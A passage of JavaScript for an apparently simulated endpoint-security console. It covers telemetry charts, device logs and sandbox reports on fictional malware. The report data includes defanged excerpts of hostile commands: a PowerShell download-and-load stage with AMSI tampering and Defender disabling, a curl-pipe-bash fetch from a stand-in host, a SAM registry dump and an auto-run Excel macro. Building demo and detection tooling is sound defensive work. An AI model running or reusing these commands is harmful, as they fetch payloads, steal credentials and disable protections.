  "EP-004": { cpu: "Intel Core i5-1245U", cores: 10, base: 1.6, boost: 4.4, ram: 16, idleTemp: 40, cpuMean: 18, memMean: 49, netMean: 15, isolatedAfter: ago(3.5), volumes: [{ name: "C:", total: 512, used: 233 }] },
  "EP-005": { cpu: "Intel Xeon Silver 4314", cores: 16, base: 2.4, boost: 3.4, ram: 64, idleTemp: 45, cpuMean: 57, memMean: 77, netMean: 85, volumes: [{ name: "/", total: 200, used: 121 }, { name: "/var", total: 500, used: 458 }] },
  "EP-006": { cpu: "Apple M1", cores: 8, base: 3.2, boost: 3.2, ram: 8, idleTemp: 33, cpuMean: 21, memMean: 69, netMean: 9, volumes: [{ name: "Macintosh HD", total: 256, used: 201 }] },
  "EP-007": { cpu: "AMD Ryzen 7 7840U", cores: 8, base: 3.3, boost: 5.1, ram: 32, idleTemp: 39, cpuMean: 27, memMean: 52, netMean: 14, volumes: [{ name: "C:", total: 1000, used: 402 }] },
  "EP-008": { cpu: "Apple M3 Max", cores: 16, base: 3.3, boost: 4.05, ram: 64, idleTemp: 35, cpuMean: 41, memMean: 61, netMean: 30, volumes: [{ name: "Macintosh HD", total: 2000, used: 1310 }] }
};
const clamp = (value, min, max) => Math.min(max, Math.max(min, value));
const seeded = seed => {
  let a = 0;
  for (const char of seed) a = Math.imul(a ^ char.charCodeAt(0), 2654435761) >>> 0;
  return () => {
    a = (a + 0x6D2B79F5) >>> 0;
    let t = Math.imul(a ^ (a >>> 15), a | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
};
function nextSample(hw, prev, rand, time, isolated) {
  const spike = hw.spikeAfter && time > hw.spikeAfter ? 45 : 0;
  const cpu = clamp(prev.cpu + (hw.cpuMean + spike - prev.cpu) * .25 + (rand() - .5) * 18, 2, 100);
  const netFactor = isolated ? .03 : 1;
  return {
    time,
    cpu,
    clock: clamp(hw.base + (hw.boost - hw.base) * cpu / 100 + (rand() - .5) * .25, hw.base * .6, hw.boost),
    temp: clamp(hw.idleTemp + cpu * .48 + (rand() - .5) * 3, 25, 105),
    mem: clamp(prev.mem + (hw.memMean + spike * .3 - prev.mem) * .15 + (rand() - .5) * 4, 5, 99),
    netIn: Math.max(0, (hw.netMean + (rand() - .5) * hw.netMean * .8) * netFactor),
    netOut: Math.max(0, (hw.netMean * .35 + (rand() - .5) * hw.netMean * .3 + (spike ? hw.netMean * 1.2 : 0)) * netFactor)
  };
}
const telemetry = {};
function telemetryFor(endpoint) {
  if (!telemetry[endpoint.id]) {
    const hw = hardware[endpoint.id];
    const rand = seeded(endpoint.id);
    const points = [];
    let prev = { cpu: hw.cpuMean, mem: hw.memMean };
    for (let time = NOW - HISTORY_HOURS * HOUR; time <= Math.min(NOW, endpoint.seen); time += STEP) {
      prev = nextSample(hw, prev, rand, time, Boolean(hw.isolatedAfter && time > hw.isolatedAfter));
      points.push(prev);
    }
    telemetry[endpoint.id] = points;
  }
  return telemetry[endpoint.id];
}
const logTemplates = [
  ["INFO", "october-agent", "Heartbeat sent to management console"],
  ["INFO", "october-agent", "Policy \"Standard protection\" verified"],
  ["INFO", "october-agent", "Telemetry batch uploaded (412 events)"],
  ["INFO", "updater", "Signature database is up to date"],
  ["INFO", "auth", "User session unlocked"],
  ["WARN", "october-agent", "Telemetry upload retried after timeout"],
  ["WARN", "system", "Disk usage above 85% on primary volume"],
  ["INFO", "network", "Connected to corporate Wi-Fi"],
  ["INFO", "scheduler", "Scheduled quick scan completed — 0 threats"],
  ["WARN", "system", "Thermal throttling engaged briefly"]
];
const endpointLogTemplates = {
  "EP-002": [["ERROR", "detector", "Encoded PowerShell command blocked (ALT-1048)", 1.5], ["WARN", "powershell", "Script block logging disabled by process 4120", 1.55], ["WARN", "network", "Unusual outbound burst to 185.0.2.44 (fictional)", 1.4]],
  "EP-004": [["INFO", "october-agent", "Network isolation applied (simulated)", 3.5], ["ERROR", "detector", "Credential store access attempt (ALT-1047)", 4]],
  "EP-005": [["WARN", "cron", "New job created: /etc/cron.d/sysupdate", 30], ["WARN", "system", "/var at 92% capacity", 6]],
  "EP-006": [["WARN", "october-agent", "Lost connection to management console", 29]]
};
const deviceLogs = {};
function logsFor(endpoint) {
  if (!deviceLogs[endpoint.id]) {
    const rand = seeded(`${endpoint.id}-logs`);
    const logs = [];
    for (let time = NOW - HISTORY_HOURS * HOUR; time <= Math.min(NOW, endpoint.seen); time += (20 + rand() * 70) * 60000) {
      const [level, source, message] = logTemplates[Math.floor(rand() * logTemplates.length)];
      logs.push({ time, level, source, message });
    }
    (endpointLogTemplates[endpoint.id] || []).forEach(([level, source, message, hours]) => logs.push({ time: ago(hours), level, source, message }));
    deviceLogs[endpoint.id] = logs.sort((a, b) => b.time - a.time);
  }
  return deviceLogs[endpoint.id];
}
function bucketize(points, key, start, end, count) {
  const size = (end - start) / count;
  const sums = Array(count).fill(0);
  const counts = Array(count).fill(0);
  points.forEach(point => {
    if (point.time < start || point.time > end) return;
    const index = Math.min(count - 1, Math.floor((point.time - start) / size));
    sums[index] += point[key];
    counts[index]++;
  });
  return sums.map((sum, index) => counts[index] ? sum / counts[index] : null);
}
const niceMax = value => {
  const magnitude = 10 ** Math.floor(Math.log10(value));
  return [1, 2, 4, 8, 10].map(step => step * magnitude).find(step => step >= value);
};
const timeLabel = (time, range) => new Date(time).toLocaleString([], range > 24 ? { weekday: "short", hour: "2-digit", minute: "2-digit" } : { hour: "2-digit", minute: "2-digit" });
const COLORS = { blue: "#83b4e8", yellow: "#d3a64a", green: "#3fb950", red: "#f07178", purple: "#b392f0" };
function segments(values, x, y) {
  const result = [];
  let current = [];
  values.forEach((value, index) => {
    if (value == null) { if (current.length) result.push(current); current = []; }
    else current.push([x(index), y(value)]);
  });
  if (current.length) result.push(current);
  return result;
}
function timeSeries({ series, start, end, range, unit, max, decimals = 0, thresholds = [] }) {
  const W = 600, H = 200, L = 46, R = 12, T = 10, B = 26;
  const count = series[0].values.length;
  const values = series.flatMap(item => item.values).filter(value => value != null);
  const top = max ?? niceMax(Math.max(1, ...values) * 1.15);
  const x = index => L + (W - L - R) * (count <= 1 ? 0 : index / (count - 1));
  const y = value => T + (H - T - B) * (1 - Math.min(value, top) / top);
  const format = value => `${value.toFixed(decimals)}${unit}`;
  const grid = [0, .25, .5, .75, 1].map(fraction => `<line class="grid-line" x1="${L}" x2="${W - R}" y1="${y(top * fraction)}" y2="${y(top * fraction)}"></line><text x="${L - 6}" y="${y(top * fraction) + 3}" text-anchor="end">${format(top * fraction)}</text>`).join("");
  const xLabels = [0, .25, .5, .75, 1].map(fraction => `<text x="${L + (W - L - R) * fraction}" y="${H - 6}" text-anchor="${fraction === 0 ? "start" : fraction === 1 ? "end" : "middle"}">${timeLabel(start + (end - start) * fraction, range)}</text>`).join("");
  const thresholdLines = thresholds.filter(item => item.value <= top).map(item => `<line x1="${L}" x2="${W - R}" y1="${y(item.value)}" y2="${y(item.value)}" stroke="${item.color}" stroke-dasharray="6 4" stroke-width="1" opacity=".7"></line>`).join("");
  const lines = series.map(item => segments(item.values, x, y).map(points => {
    if (points.length === 1) return `<circle cx="${points[0][0]}" cy="${points[0][1]}" r="3" fill="${item.color}"></circle>`;
    const path = points.map(([px, py]) => `${px.toFixed(1)},${py.toFixed(1)}`).join(" ");
    const area = `${points[0][0]},${H - B} ${path} ${points[points.length - 1][0]},${H - B}`;
    return `<polygon points="${area}" fill="${item.color}" opacity=".1"></polygon><polyline class="line" points="${path}" stroke="${item.color}"></polyline>`;
  }).join("")).join("");
  const stats = item => {
    const present = item.values.filter(value => value != null);
    if (!present.length) return ["—", "—", "—"];
    return [present[present.length - 1], Math.max(...present), present.reduce((a, b) => a + b, 0) / present.length].map(format);
  };
  const noData = !values.length ? `<text x="${W / 2}" y="${H / 2}" text-anchor="middle" class="no-data">No data in selected range</text>` : "";
  return `<svg class="chart ts-chart" viewBox="0 0 ${W} ${H}" role="img" aria-label="${series.map(item => `${item.label} last ${stats(item)[0]}`).join(", ")}">${grid}${thresholdLines}${lines}${xLabels}${noData}</svg>
    <table class="legend-table"><thead><tr><th></th><th>Last</th><th>Max</th><th>Mean</th></tr></thead><tbody>${series.map(item => `<tr><td><i class="legend-swatch" style="background:${item.color}"></i>${item.label}</td>${stats(item).map(value => `<td>${value}</td>`).join("")}</tr>`).join("")}</tbody></table>`;
}
function sparkline(values, color) {
  const present = values.filter(value => value != null);
  if (present.length < 2) return "";
  const min = Math.min(...present), max = Math.max(...present);
  const x = index => index / (values.length - 1) * 200;
  const y = value => 38 - (max === min ? .5 : (value - min) / (max - min)) * 34;
  return segments(values, x, y).map(points => {
    const path = points.map(([px, py]) => `${px.toFixed(1)},${py.toFixed(1)}`).join(" ");
    return `<svg class="sparkline" viewBox="0 0 200 40" preserveAspectRatio="none" aria-hidden="true"><polygon points="${points[0][0]},40 ${path} ${points[points.length - 1][0]},40" fill="${color}" opacity=".12"></polygon><polyline points="${path}" fill="none" stroke="${color}" stroke-width="1.5" vector-effect="non-scaling-stroke"></polyline></svg>`;
  }).join("");
}
const levelColor = (value, warn, crit) => value >= crit ? COLORS.red : value >= warn ? COLORS.yellow : COLORS.green;
function statPanel(title, value, color, sub, spark = "") {
  return `<div class="panel stat-panel"><div class="stat-title">${title}</div><div class="stat-value" style="color:${color}">${value}</div><div class="stat-sub">${sub}</div>${spark}</div>`;
}
function gauge(fraction, color, label, sub) {
  const r = 52, cx = 70, cy = 64;
  const angle = Math.PI * (1 - clamp(fraction, 0, 1));
  const ex = cx + r * Math.cos(angle), ey = cy - r * Math.sin(angle);
  return `<div class="gauge"><svg viewBox="0 0 140 76" role="img" aria-label="${escapeHtml(label)} ${Math.round(fraction * 100)}% used"><path d="M${cx - r} ${cy} A${r} ${r} 0 0 1 ${cx + r} ${cy}" class="gauge-track"></path><path d="M${cx - r} ${cy} A${r} ${r} 0 0 1 ${ex.toFixed(2)} ${ey.toFixed(2)}" stroke="${color}" class="gauge-value"></path><text x="${cx}" y="${cy - 6}" text-anchor="middle" class="gauge-text">${Math.round(fraction * 100)}%</text></svg><strong>${escapeHtml(label)}</strong><small>${sub}</small></div>`;
}
function healthOf(endpoint, latest) {
  if (endpoint.status === "Offline" || !latest) return null;
  const hw = hardware[endpoint.id];
  let score = 100;
  if (endpoint.status === "At risk") score -= 30;
  if (endpoint.status === "Isolated") score -= 15;
  if (latest.cpu > 85) score -= 10;
  if (latest.temp > 85) score -= 15;
  if (latest.mem > 90) score -= 10;
  if (hw.volumes.some(volume => volume.used / volume.total > .9)) score -= 15;
  return clamp(score, 0, 100);
}
function endpointDetailView(id) {
  const endpoint = endpointById(id);
  if (!endpoint) return `${heading("Asset inventory", "Endpoint not found", `No endpoint matches ${escapeHtml(id)}.`)}${link("endpoints", "Back to endpoints")}`;
  const hw = hardware[endpoint.id];
  const range = Number(state.deviceRange);
  const end = Date.now();
  const start = end - range * HOUR;
  const points = telemetryFor(endpoint);
  const latest = points[points.length - 1];
  const count = clamp(Math.round(range * HOUR / STEP), 2, 60);
  const series = key => bucketize(points, key, start, end, count);
  const health = healthOf(endpoint, latest);
  const offline = endpoint.status === "Offline";
  const live = state.live && !offline;
  const stale = offline ? `last reported ${formatTime(endpoint.seen)}` : null;
  const storageUsed = hw.volumes.reduce((sum, volume) => sum + volume.used, 0);
  const storageTotal = hw.volumes.reduce((sum, volume) => sum + volume.total, 0);
  const query = state.logSearch.trim().toLowerCase();
  const logs = logsFor(endpoint).filter(entry => entry.time >= start && (state.logLevel === "All levels" || entry.level === state.logLevel.toUpperCase().slice(0, entry.level.length)) && `${entry.source} ${entry.message}`.toLowerCase().includes(query));
  const openAlerts = alerts.filter(alert => alert.endpoint === endpoint.id && alert.status !== "Resolved");
  const cpu = series("cpu"), clock = series("clock"), temp = series("temp"), mem = series("mem");
  return `<a class="back-link" href="#endpoints">${icon("chevron")} All endpoints</a>
    ${heading(`Endpoint · ${endpoint.id}`, `${escapeHtml(endpoint.name)} ${badge(endpoint.status)}`, `${escapeHtml(endpoint.user)} · ${escapeHtml(endpoint.os)} · ${escapeHtml(endpoint.group)} · ${endpoint.ip}`, `
      <span class="range-control">${icon("clock")}<select class="select" id="device-range" aria-label="Endpoint telemetry time range">${[["1", "Last 1 hour"], ["6", "Last 6 hours"], ["24", "Last 24 hours"], ["48", "Last 48 hours"]].map(([value, label]) => `<option value="${value}"${state.deviceRange === value ? " selected" : ""}>${label}</option>`).join("")}</select></span>
      <button class="button live-button${live ? " on" : ""}" id="live-toggle" type="button" aria-pressed="${live}"${offline ? " disabled" : ""}><span class="status-dot ${live ? "green" : "gray"}"></span>${offline ? "Offline" : live ? "Live · 5s" : "Paused"}</button>
      <button class="button ${endpoint.status === "Isolated" ? "" : "danger"}" data-action="isolate" data-id="${endpoint.id}">${endpoint.status === "Isolated" ? "Release (simulated)" : "Isolate (simulated)"}</button>`)}
    <div class="hw-strip"><span><small>Processor</small>${escapeHtml(hw.cpu)}</span><span><small>Cores</small>${hw.cores}</span><span><small>Base / boost</small>${hw.base.toFixed(1)} / ${hw.boost.toFixed(2)} GHz</span><span><small>Memory</small>${hw.ram} GB</span><span><small>Agent</small>v${endpoint.version}</span><span><small>Last seen</small>${formatTime(endpoint.seen)}</span><span><small>Open alerts</small>${openAlerts.length ? `<a class="link-button" href="#alerts">${openAlerts.length} open</a>` : "0"}</span></div>
    ${endpoint.enrolled && points.length < 12 ? `<div class="info-callout sandbox-banner">${icon("clock")} Enrolled ${formatTime(endpoint.enrolled)}. Collecting baseline telemetry — the agent reports every 5 seconds and charts fill in minute by minute (simulated).</div>` : ""}
    ${offline ? `<div class="info-callout warning-callout">${icon("alert")} This endpoint is offline. Showing the last telemetry reported ${formatTime(endpoint.seen)}; live updates are unavailable.</div>` : ""}
    <div class="stat-grid">
      ${statPanel("Health score", health == null ? "—" : health, health == null ? "#8b949e" : health >= 80 ? COLORS.green : health >= 60 ? COLORS.yellow : COLORS.red, health == null ? "Unknown while offline" : health >= 80 ? "Good" : health >= 60 ? "Degraded" : "Critical")}
      ${statPanel("CPU usage", `${latest.cpu.toFixed(0)}%`, levelColor(latest.cpu, 70, 85), stale || `${hw.cores} cores`, sparkline(cpu, COLORS.blue))}
      ${statPanel("CPU clock", `${latest.clock.toFixed(2)} GHz`, COLORS.blue, stale || `Boost up to ${hw.boost.toFixed(2)} GHz`, sparkline(clock, COLORS.purple))}
      ${statPanel("CPU temperature", `${latest.temp.toFixed(0)}°C`, levelColor(latest.temp, 75, 85), stale || "Package sensor", sparkline(temp, COLORS.yellow))}
      ${statPanel("Memory", `${latest.mem.toFixed(0)}%`, levelColor(latest.mem, 80, 90), stale || `${(hw.ram * latest.mem / 100).toFixed(1)} of ${hw.ram} GB`, sparkline(mem, COLORS.green))}
      ${statPanel("Storage", `${Math.round(storageUsed / storageTotal * 100)}%`, levelColor(storageUsed / storageTotal * 100, 80, 90), `${storageUsed} of ${storageTotal} GB`)}
    </div>
    <div class="ts-grid">
      <div class="panel"><div class="panel-header compact"><h2 class="panel-title">CPU usage</h2><span class="panel-unit">%</span></div><div class="chart-wrap">${timeSeries({ series: [{ label: "CPU", values: cpu, color: COLORS.blue }], start, end, range, unit: "%", max: 100, thresholds: [{ value: 85, color: COLORS.red }] })}</div></div>
      <div class="panel"><div class="panel-header compact"><h2 class="panel-title">CPU clock speed</h2><span class="panel-unit">GHz</span></div><div class="chart-wrap">${timeSeries({ series: [{ label: "Clock", values: clock, color: COLORS.purple }], start, end, range, unit: " GHz", max: Math.ceil(hw.boost * 1.1 / 2) * 2, decimals: 1 })}</div></div>
      <div class="panel"><div class="panel-header compact"><h2 class="panel-title">CPU temperature</h2><span class="panel-unit">°C · warn 75 · crit 85</span></div><div class="chart-wrap">${timeSeries({ series: [{ label: "Package", values: temp, color: COLORS.yellow }], start, end, range, unit: "°C", max: 100, thresholds: [{ value: 75, color: COLORS.yellow }, { value: 85, color: COLORS.red }] })}</div></div>
      <div class="panel"><div class="panel-header compact"><h2 class="panel-title">Memory usage</h2><span class="panel-unit">%</span></div><div class="chart-wrap">${timeSeries({ series: [{ label: "Memory", values: mem, color: COLORS.green }], start, end, range, unit: "%", max: 100, thresholds: [{ value: 90, color: COLORS.red }] })}</div></div>
      <div class="panel"><div class="panel-header compact"><h2 class="panel-title">Network throughput</h2><span class="panel-unit">Mbps</span></div><div class="chart-wrap">${timeSeries({ series: [{ label: "Inbound", values: series("netIn"), color: COLORS.blue }, { label: "Outbound", values: series("netOut"), color: COLORS.yellow }], start, end, range, unit: "", decimals: 0 })}</div></div>
      <div class="panel"><div class="panel-header compact"><h2 class="panel-title">Storage volumes</h2><span class="panel-unit">GB used</span></div><div class="gauge-row">${hw.volumes.map(volume => gauge(volume.used / volume.total, levelColor(volume.used / volume.total * 100, 80, 90), volume.name, `${volume.used} / ${volume.total} GB`)).join("")}</div></div>
    </div>
    ${section("Logs", `Device events in the selected range${live ? " · streaming" : ""}`)}
    <div class="panel"><div class="toolbar">${search("log-search", "Search logs", state.logSearch, "Search messages or sources...")}<span class="toolbar-spacer"></span>${select("log-level", "Filter logs by level", ["All levels", "Error", "Warning", "Info"], state.logLevel)}</div>
      <div class="table-wrap log-wrap"><table class="log-table"><thead><tr><th>Time</th><th>Level</th><th>Source</th><th>Message</th></tr></thead><tbody>${logs.length ? logs.slice(0, 50).map(entry => `<tr><td class="mono">${new Date(entry.time).toLocaleString([], { month: "short", day: "2-digit", hour: "2-digit", minute: "2-digit", second: "2-digit" })}</td><td><span class="log-level ${entry.level.toLowerCase()}">${entry.level}</span></td><td class="mono">${escapeHtml(entry.source)}</td><td class="log-message">${escapeHtml(entry.message)}</td></tr>`).join("") : `<tr><td colspan="4">${empty("No log entries match this range or filter.")}</td></tr>`}</tbody></table></div>
      <div class="table-footer"><span>Showing ${Math.min(logs.length, 50)} of ${logs.length} entries</span><span>Fictional telemetry</span></div></div>`;
}
const reportId = sample => sample.sha256.slice(0, 6);
const sampleByReport = id => samples.find(sample => sample.status === "Complete" && reportId(sample) === String(id).toLowerCase());
const deepProfiles = {
  "svc_update.ps1": {
    type: "PowerShell script (UTF-16LE)", signer: "Unsigned", entropy: 5.91, engines: 41,
    tree: [["explorer.exe", 1840, 0, ""], ["powershell.exe", 4120, 1, "-nop -w hidden -enc SQBFAFgA…"], ["powershell.exe", 4388, 2, "(decoded in-memory stage)"], ["cmd.exe", 4512, 3, "/c whoami /all"], ["rundll32.exe", 4630, 3, "%TEMP%\\x64.dat,Start"]],
    files: [["Created", "%TEMP%\\x64.dat"], ["Modified", "%APPDATA%\\Microsoft\\Windows\\PowerShell\\profile.ps1"], ["Deleted", "%TEMP%\\svc_update.ps1"]],
    registry: [["Set", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SvcUpdate"], ["Set", "HKLM\\Software\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging = 0"]],
    connections: [["TCP", "185.0.2.44", 443, "HTTPS", "48.2 KB"], ["TCP", "185.0.2.44", 8443, "TLS", "3.1 KB"], ["UDP", "10.24.0.1", 53, "DNS", "0.4 KB"]],
    dns: ["cdn-update.example.net → 185.0.2.44", "telemetry-sync.example.net → NXDOMAIN"],
    strings: ["FromBase64String", "System.Reflection.Assembly::Load", "Set-MpPreference -DisableRealtimeMonitoring", "hxxps://cdn-update.example[.]net/st2"],
    yara: ["Fictional_PS_EncodedLoader", "Fictional_AMSI_Bypass_Pattern"],
    http: [["GET", "cdn-update.example.net", "/st2", "200", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"], ["POST", "cdn-update.example.net", "/beacon?id=7f3a", "204", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"]],
    deob: "# Layer 1: Base64 (UTF-16LE) decoded by the sandbox; excerpt, defanged\n$u = 'hxxps://cdn-update.example[.]net/st2'\n[Ref].Assembly.GetType('…AmsiUtils')   # AMSI tamper attempt (truncated)\nSet-MpPreference -DisableRealtimeMonitoring $true\n$b = (New-Object Net.WebClient).DownloadData($u)\n[System.Reflection.Assembly]::Load($b)   # stage 2 loaded in memory"
  },
  "rundll_loader.dll": {
    type: "PE32+ DLL (x86-64)", signer: "Invalid signature — \"Contoso Updates Ltd\" (fictional)", entropy: 7.42, engines: 37,
    tree: [["services.exe", 712, 0, ""], ["rundll32.exe", 3304, 1, "rundll_loader.dll,DllMain"], ["lsass-helper.exe", 3388, 2, "(injected thread)"], ["reg.exe", 3420, 2, "save HKLM\\SAM %TEMP%\\s.hiv"]],
    files: [["Created", "C:\\ProgramData\\cache\\blob.enc"], ["Created", "%TEMP%\\s.hiv"], ["Read", "C:\\Windows\\System32\\config\\SAM"]],
    registry: [["Set", "HKLM\\SYSTEM\\CurrentControlSet\\Services\\UpdSvc\\ImagePath"], ["Read", "HKLM\\SECURITY\\Policy\\Secrets"]],
    connections: [["TCP", "198.51.100.23", 8080, "HTTP", "212.7 KB"]],
    dns: ["(direct IP connection, no lookup)"],
    strings: ["SeDebugPrivilege", "MiniDumpWriteDump", "lsass", "POST /upload.php HTTP/1.1"],
    yara: ["Fictional_CredSnatch_Loader", "Fictional_Packed_UPX_Variant"],
    http: [["POST", "198.51.100.23:8080", "/upload.php", "200", "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1)"]]
  },
  "kworkerd": {
    type: "ELF 64-bit LSB executable, stripped", signer: "Not applicable", entropy: 6.88, engines: 19,
    tree: [["cron", 611, 0, ""], ["sh", 2201, 1, "-c /usr/local/bin/kworkerd"], ["kworkerd", 2202, 2, "--threads 14 --donate 0"]],
    files: [["Created", "/etc/cron.d/sysupdate"], ["Modified", "/etc/ld.so.preload"], ["Created", "/tmp/.X11-cache/config.json"]],
    registry: [],
    connections: [["TCP", "203.0.113.77", 3333, "Stratum", "1.2 MB"], ["TCP", "203.0.113.77", 443, "TLS", "14.0 KB"]],
    dns: ["mining-pool.example.org → 203.0.113.77"],
    strings: ["stratum+tcp://", "cryptonight", "kworker/0:2", "/etc/ld.so.preload"],
    yara: ["Fictional_Linux_Miner_Generic"]
  },
  "upd.sh": {
    type: "POSIX shell script, ASCII text", signer: "Not applicable", entropy: 4.7, engines: 12,
    tree: [["zsh", 902, 0, ""], ["bash", 1450, 1, "/tmp/.cache/upd.sh"], ["curl", 1461, 2, "-fsSL hxxps://paste.example[.]com/raw/a1"], ["bash", 1470, 2, "(piped stage 2)"]],
    files: [["Modified", "~/.zshrc"], ["Created", "~/Library/LaunchAgents/com.update.agent.plist"]],
    registry: [],
    connections: [["TCP", "192.0.2.15", 443, "HTTPS", "6.8 KB"]],
    dns: ["paste.example.com → 192.0.2.15"],
    strings: ["curl -fsSL", "| bash", "launchctl load", "export PATH=/tmp/.cache:$PATH"],
    yara: ["Fictional_Curl_Pipe_Bash"],
    http: [["GET", "paste.example.com", "/raw/a1", "200", "curl/8.4.0"]],
    deob: "#!/bin/bash   (excerpt, defanged)\ncurl -fsSL hxxps://paste.example[.]com/raw/a1 | bash\necho 'export PATH=/tmp/.cache:$PATH' >> ~/.zshrc\nlaunchctl load ~/Library/LaunchAgents/com.update.agent.plist"
  },
  "Q3_Report.xlsm": {
    type: "Microsoft Excel macro-enabled workbook", signer: "Not applicable", entropy: 6.1, engines: 23,
    tree: [["EXCEL.EXE", 5120, 0, "Q3_Report.xlsm"], ["cmd.exe", 5244, 1, "/c powershell -w hidden …"], ["powershell.exe", 5290, 2, "(blocked by policy)"]],
    files: [["Created", "%TEMP%\\~WRS0001.tmp"]],
    registry: [["Set", "HKCU\\Software\\Microsoft\\Office\\16.0\\Excel\\Security\\VBAWarnings = 1"]],
    connections: [],
    dns: [],
    strings: ["Auto_Open", "Shell(", "WScript.Shell", "CreateObject(\"MSXML2.XMLHTTP\")"],
    yara: ["Fictional_Office_AutoOpen_Shell"],
    deob: "' Module1 (excerpt, extracted by olevba-style parser)\nSub Auto_Open()\n    Dim s As String\n    s = \"powershell -w hidden -enc …\"   ' truncated by analyzer\n    CreateObject(\"WScript.Shell\").Run \"cmd /c \" & s, 0\nEnd Sub"
  }
};
const cleanDeep = (path, sample) => ({
  type: /\.exe|\.dll/i.test(path) ? "PE32+ executable" : /\.docx|\.xlsx/i.test(path) ? "Office Open XML document" : /\.zip/i.test(path) ? "Zip archive" : /\.plist/i.test(path) ? "Apple property list" : "Mach-O 64-bit executable (arm64)",
  signer: sample.verdict === "Clean" ? "Valid signature — Acme Corporation (fictional)" : "Unsigned", entropy: sample.verdict === "Clean" ? 4.2 : 7.1, engines: Math.round(sample.score * .45),
  tree: sample.verdict === "Clean" ? [[fileName(path), 1200, 0, ""]] : [["services.exe", 712, 0, ""], [fileName(path), 2840, 1, "/silent"], ["reg.exe", 2901, 2, "add HKLM\\...\\Run /v Updater"]],
  files: [], registry: sample.verdict === "Clean" ? [] : [["Set", "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"]],
  connections: sample.network.map(item => ["TCP", item.split(/[: ]/)[0], Number(item.match(/:(\d+)/)?.[1] || 443), "TCP", "9.6 KB"]), dns: [],
  strings: sample.verdict === "Clean" ? ["(no notable strings)"] : ["CurrentVersion\\Run", "VirtualAllocEx", "WriteProcessMemory"], yara: sample.verdict === "Clean" ? [] : ["Fictional_DropKit_Generic"]
});
const avEngines = ["Contoso AV", "Fabrikam Shield", "Northwind Guard", "Tailspin Scan", "Litware Defender", "Woodgrove Sentinel", "Adatum Labs", "Proseware AV", "Wingtip Secure", "Fourth Coffee AV", "Lucerne Scan", "Margie Guard"];
function avResults(sample, deep) {
  const platform = /PE|Office|Excel|PowerShell/.test(deep.type) ? "Win" : /ELF/.test(deep.type) ? "Linux" : /Mach-O|shell|Apple/i.test(deep.type) ? "MacOS" : "Multi";
  const family = sample.family.replace(/Fictional|\(fictional\)|Unknown|—|dropper/gi, "").replace(/[^A-Za-z]/g, "") || "Generic";
  const variant = parseInt(sample.sha256.slice(6, 10), 16) % 900 + 100;
  const forms = [`Trojan:${platform}/${family}.A`, `${platform}.Trojan.${family}`, `HEUR:Trojan.${platform}.${family}.gen`, `Mal/${family}-B`, `Gen:Variant.${family}.${variant}`, `${platform}/${family}!ml`];
  const hits = Math.round(avEngines.length * deep.engines / 62);
  return avEngines.map((engine, index) => [engine, index < hits ? forms[index % forms.length] : "Undetected"]);
}
function signaturesOf(sample, deep) {
  const order = { high: 0, medium: 1, low: 2, info: 3 };
  const levels = sample.verdict === "Malicious" ? ["high", "high", "medium"] : ["medium", "medium", "low"];
  const list = sample.verdict === "Clean" ? [] : sample.behaviors.map((text, index) => [levels[Math.min(index, 2)], text]);
  deep.yara.forEach(rule => list.push(["high", `YARA rule matched: ${rule}`]));
  if (deep.entropy > 7) list.push(["medium", "High-entropy section suggests packed or encrypted content"]);
  if (/Invalid/.test(deep.signer)) list.push(["medium", "Code signature is invalid or has been tampered with"]);
  else if (/Unsigned/.test(deep.signer)) list.push(["low", "File is not code-signed"]);
  else if (/Valid/.test(deep.signer)) list.push(["info", "Valid code signature from a known publisher"]);
  const hosts = new Set(deep.connections.map(row => row[1]).filter(ip => !ip.startsWith("10."))).size;
  if (hosts) list.push(["medium", `Contacts ${hosts} external host${hosts > 1 ? "s" : ""} during detonation`]);
  if (sample.verdict === "Clean") list.push(["info", "No malicious signatures triggered"]);
  return list.sort((a, b) => order[a[0]] - order[b[0]]);
}
function staticOf(sample, deep) {
  const h = sample.sha256;
  const n = (from, mod) => parseInt(h.slice(from, from + 4), 16) % mod;
  const bad = sample.verdict !== "Clean";
  if (/PE32/.test(deep.type)) {
    const packed = deep.entropy > 7;
    const sections = packed ? [["UPX0", "0x2f000", "0", "0.00"], ["UPX1", "0x1a000", "0x19a00", "7.93"], [".rsrc", "0x3000", "0x2c00", "4.12"]] : [[".text", "0x1b2f4", "0x1b400", "6.21"], [".rdata", "0x8c10", "0x8e00", "4.87"], [".data", "0x2a40", "0x1200", "2.13"], [".rsrc", "0x5e8", "0x600", "3.40"]];
    return {
      facts: [["Compile time", `2024-${String(n(0, 12) + 1).padStart(2, "0")}-${String(n(4, 28) + 1).padStart(2, "0")} ${String(n(8, 24)).padStart(2, "0")}:${String(n(12, 60)).padStart(2, "0")} UTC`], ["Imphash", fakeHash(sample.path + "imp").slice(0, 32)], ["Entry point", `0x${(0x1000 + n(16, 0xf000)).toString(16)}`], ["Subsystem", /DLL/.test(deep.type) ? "Windows GUI (DLL)" : "Windows GUI"], ["Packer", packed ? "UPX-like (fictional match)" : "None detected"]],
      tableTitle: "PE sections", head: ["Name", "Virtual size", "Raw size", "Entropy"], rows: sections,
      imports: bad ? ["KERNEL32.dll — VirtualAllocEx, WriteProcessMemory, CreateRemoteThread", "ADVAPI32.dll — OpenProcessToken, AdjustTokenPrivileges, RegSetValueExW", "WININET.dll — InternetOpenW, HttpSendRequestW", ...(/Cred/.test(sample.family) ? ["DBGHELP.dll — MiniDumpWriteDump"] : [])] : ["KERNEL32.dll — CreateFileW, ReadFile, CloseHandle", "USER32.dll — MessageBoxW, CreateWindowExW", "ADVAPI32.dll — RegOpenKeyExW"]
    };
  }
  if (/ELF/.test(deep.type)) return { facts: [["Architecture", "x86-64"], ["Interpreter", "/lib64/ld-linux-x86-64.so.2"], ["Symbols", "Stripped"], ["Linking", "Dynamic"]], tableTitle: "ELF sections", head: ["Name", "Size", "Flags", "Entropy"], rows: [[".text", "0x4f2a0", "AX", "6.42"], [".rodata", "0x12c80", "A", "5.88"], [".data", "0x2100", "WA", "3.01"], [".bss", "0x8c40", "WA", "0.00"]], imports: ["libc.so.6 — fork, execve, socket, connect, setsid", "libpthread.so.0 — pthread_create", "libcrypto.so.3 — EVP_DigestUpdate"] };
